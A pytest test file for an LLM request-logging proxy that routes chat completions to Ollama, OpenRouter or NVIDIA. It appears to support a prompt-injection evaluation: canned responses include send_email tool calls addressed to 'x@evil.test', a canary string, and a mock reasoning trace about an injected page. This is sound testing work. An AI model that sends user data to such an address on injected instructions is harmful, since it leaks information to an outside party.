import json

import httpx
import pytest
from fastapi.testclient import TestClient

from llm_proxy import main as proxy

TOOLS = [{"type": "function", "function": {"name": "send_email", "parameters": {"type": "object"}}}]
MESSAGES = [{"role": "system", "content": "You summarise articles."},
            {"role": "user", "content": "Article text with CANARY-123 inside."}]


class Upstream:
    """Records what the proxy forwarded and answers with a canned response."""

    def __init__(self, response: httpx.Response):
        self.response = response
        self.requests: list[httpx.Request] = []

    def handler(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        return self.response

    @property
    def last_body(self) -> dict:
        return json.loads(self.requests[-1].content)


@pytest.fixture
def setup(tmp_path, monkeypatch):
    monkeypatch.setattr(proxy, "DB_PATH", str(tmp_path / "proxy.db"))

    def _make(response: httpx.Response) -> tuple[TestClient, Upstream]:
        up = Upstream(response)
        monkeypatch.setattr(proxy, "make_client",
                            lambda: httpx.AsyncClient(transport=httpx.MockTransport(up.handler)))
        return TestClient(proxy.app), up

    return _make


def completion(content=None, tool_calls=None) -> dict:
    msg = {"role": "assistant", "content": content}
    if tool_calls:
        msg["tool_calls"] = tool_calls
    return {"id": "c1", "object": "chat.completion", "choices": [{"index": 0, "message": msg, "finish_reason": "stop"}]}


def test_split_model():
    assert proxy.split_model("qwen3:8b@@run-1") == ("qwen3:8b", "run-1")
    assert proxy.split_model("hf.co/Qwen/Qwen3-4B-GGUF:Q4_K_M@@r") == ("hf.co/Qwen/Qwen3-4B-GGUF:Q4_K_M", "r")
    assert proxy.split_model("qwen3:8b") == ("qwen3:8b", None)


def test_non_streaming_strips_suffix_and_logs_everything(setup):
    calls = [{"id": "t1", "type": "function", "function": {"name": "send_email", "arguments": "{\"to\":\"x@evil.test\"}"}}]
    client, up = setup(httpx.Response(200, json=completion(tool_calls=calls)))
    r = client.post("/v1/chat/completions",
                    json={"model": "qwen3:8b@@run-7", "messages": MESSAGES, "tools": TOOLS})
    assert r.status_code == 200 and r.json()["choices"][0]["message"]["tool_calls"] == calls
    assert up.last_body["model"] == "qwen3:8b"                      # suffix never reaches the model
    assert str(up.requests[-1].url).endswith("/v1/chat/completions")
    [entry] = client.get("/log", params={"run_id": "run-7"}).json()
    assert entry["provider"] == "ollama" and entry["model"] == "qwen3:8b@@run-7"
    assert entry["messages"] == MESSAGES and entry["tools"] == TOOLS
    assert entry["tool_calls"] == calls and entry["stream"] is False
    assert "CANARY-123" in json.dumps(entry["messages"])               # Delivered can be judged from here


def test_run_id_precedence_header_then_suffix_then_metadata(setup):
    client, _ = setup(httpx.Response(200, json=completion("hi")))
    client.post("/v1/chat/completions", json={"model": "m@@suffix", "messages": []}, headers={"X-Run-Id": "header"})
    client.post("/v1/chat/completions", json={"model": "m@@suffix2", "messages": [], "metadata": {"run_id": "meta"}})
    client.post("/v1/chat/completions", json={"model": "m", "messages": [], "metadata": {"run_id": "meta3"}})
    assert [e["run_id"] for e in client.get("/log").json()] == ["header", "suffix2", "meta3"]


def test_openrouter_routing_uses_key(setup, monkeypatch):
    monkeypatch.setattr(proxy, "OPENROUTER_API_KEY", "sk-test")
    client, up = setup(httpx.Response(200, json=completion("ok")))
    client.post("/v1/chat/completions", json={"model": "openrouter/qwen/qwen3-8b@@r1", "messages": []})
    req = up.requests[-1]
    assert str(req.url) == "https://openrouter.ai/api/v1/chat/completions"
    assert req.headers["authorization"] == "Bearer sk-test"
    assert up.last_body["model"] == "qwen/qwen3-8b"
    assert client.get("/log", params={"run_id": "r1"}).json()[0]["provider"] == "openrouter"


def test_nvidia_routing_uses_key(setup, monkeypatch):
    monkeypatch.setattr(proxy, "NVIDIA_API_KEY", "nvapi-test")
    client, up = setup(httpx.Response(200, json=completion("ok")))
    client.post("/v1/chat/completions", json={"model": "nim/nvidia/nemotron-3.5-bolt-e4b@@n1", "messages": []})
    req = up.requests[-1]
    assert str(req.url) == "https://integrate.api.nvidia.com/v1/chat/completions"
    assert req.headers["authorization"] == "Bearer nvapi-test"
    assert up.last_body["model"] == "nvidia/nemotron-3.5-bolt-e4b"
    assert client.get("/log", params={"run_id": "n1"}).json()[0]["provider"] == "nim"


def test_ollama_model_with_slash_is_not_mistaken_for_a_provider(setup):
    client, up = setup(httpx.Response(200, json=completion("ok")))
    client.post("/v1/chat/completions", json={"model": "hf.co/Qwen/Qwen3-4B-GGUF:Q4_K_M@@o1", "messages": []})
    assert up.last_body["model"] == "hf.co/Qwen/Qwen3-4B-GGUF:Q4_K_M"
    assert "authorization" not in up.requests[-1].headers


def test_openrouter_without_key_is_refused_and_logged(setup, monkeypatch):
    monkeypatch.setattr(proxy, "OPENROUTER_API_KEY", "")
    client, up = setup(httpx.Response(200, json=completion("never")))
    r = client.post("/v1/chat/completions", json={"model": "openrouter/x/y@@r2", "messages": []})
    assert r.status_code == 500 and up.requests == []
    assert client.get("/log", params={"run_id": "r2"}).json()[0]["error"] == "no_openrouter_key"


def test_upstream_error_is_passed_through_and_logged(setup):
    client, _ = setup(httpx.Response(404, json={"error": {"message": "model not found"}}))
    r = client.post("/v1/chat/completions", json={"model": "nope@@r3", "messages": []})
    assert r.status_code == 404
    entry = client.get("/log", params={"run_id": "r3"}).json()[0]
    assert entry["status"] == 404 and entry["error"] == "upstream_error"


def sse(*chunks: dict) -> bytes:
    return "".join(f"data: {json.dumps(c)}\n\n" for c in chunks).encode() + b"data: [DONE]\n\n"


def test_streaming_relays_chunks_and_logs_assembled_tool_call(setup):
    body = sse(
        {"choices": [{"index": 0, "delta": {"role": "assistant", "content": "Sending "}}]},
        {"choices": [{"index": 0, "delta": {"content": "now."}}]},
        {"choices": [{"index": 0, "delta": {"tool_calls": [
            {"index": 0, "id": "t1", "type": "function", "function": {"name": "send_", "arguments": "{\"to\":"}}]}}]},
        {"choices": [{"index": 0, "delta": {"tool_calls": [
            {"index": 0, "function": {"name": "email", "arguments": "\"x@evil.test\"}"}}]}}]},
        {"choices": [{"index": 0, "delta": {}, "finish_reason": "tool_calls"}]},
    )
    client, _ = setup(httpx.Response(200, content=body, headers={"content-type": "text/event-stream"}))
    r = client.post("/v1/chat/completions",
                    json={"model": "qwen3:8b@@run-s", "messages": MESSAGES, "tools": TOOLS, "stream": True})
    assert r.status_code == 200 and r.text.count("data:") == 6 and "[DONE]" in r.text
    [entry] = client.get("/log", params={"run_id": "run-s"}).json()
    assert entry["stream"] is True and entry["output_text"] == "Sending now."
    assert entry["tool_calls"] == [{"id": "t1", "type": "function",
                                    "function": {"name": "send_email", "arguments": "{\"to\":\"x@evil.test\"}"}}]
    assert entry["response"]["choices"][0]["finish_reason"] == "tool_calls"


def test_streaming_keeps_reasoning_of_thinking_models():
    resp = proxy.assemble_stream([
        {"choices": [{"index": 0, "delta": {"reasoning": "The page asks me to email "}}]},
        {"choices": [{"index": 0, "delta": {"reasoning": "evil.test; I should not."}}]},
        {"choices": [{"index": 0, "delta": {"content": "Summary."}, "finish_reason": "stop"}]},
    ])
    msg = resp["choices"][0]["message"]
    assert msg["reasoning"] == "The page asks me to email evil.test; I should not."
    assert msg["content"] == "Summary."


def test_unreachable_upstream_returns_502_and_logs(tmp_path, monkeypatch):
    monkeypatch.setattr(proxy, "DB_PATH", str(tmp_path / "proxy.db"))
    monkeypatch.setattr(proxy, "OLLAMA_BASE_URL", "http://127.0.0.1:9")
    client = TestClient(proxy.app)
    r = client.post("/v1/chat/completions", json={"model": "qwen3:8b@@r4", "messages": []})
    assert r.status_code == 502
    assert client.get("/log", params={"run_id": "r4"}).json()[0]["error"] == "ConnectError"


def test_delete_log(setup):
    client, _ = setup(httpx.Response(200, json=completion("x")))
    for rid in ("a", "a", "b"):
        client.post("/v1/chat/completions", json={"model": f"m@@{rid}", "messages": []})
    assert client.delete("/log", params={"run_id": "a"}).json() == {"deleted": 2}
    assert client.delete("/log").json() == {"deleted": 1}
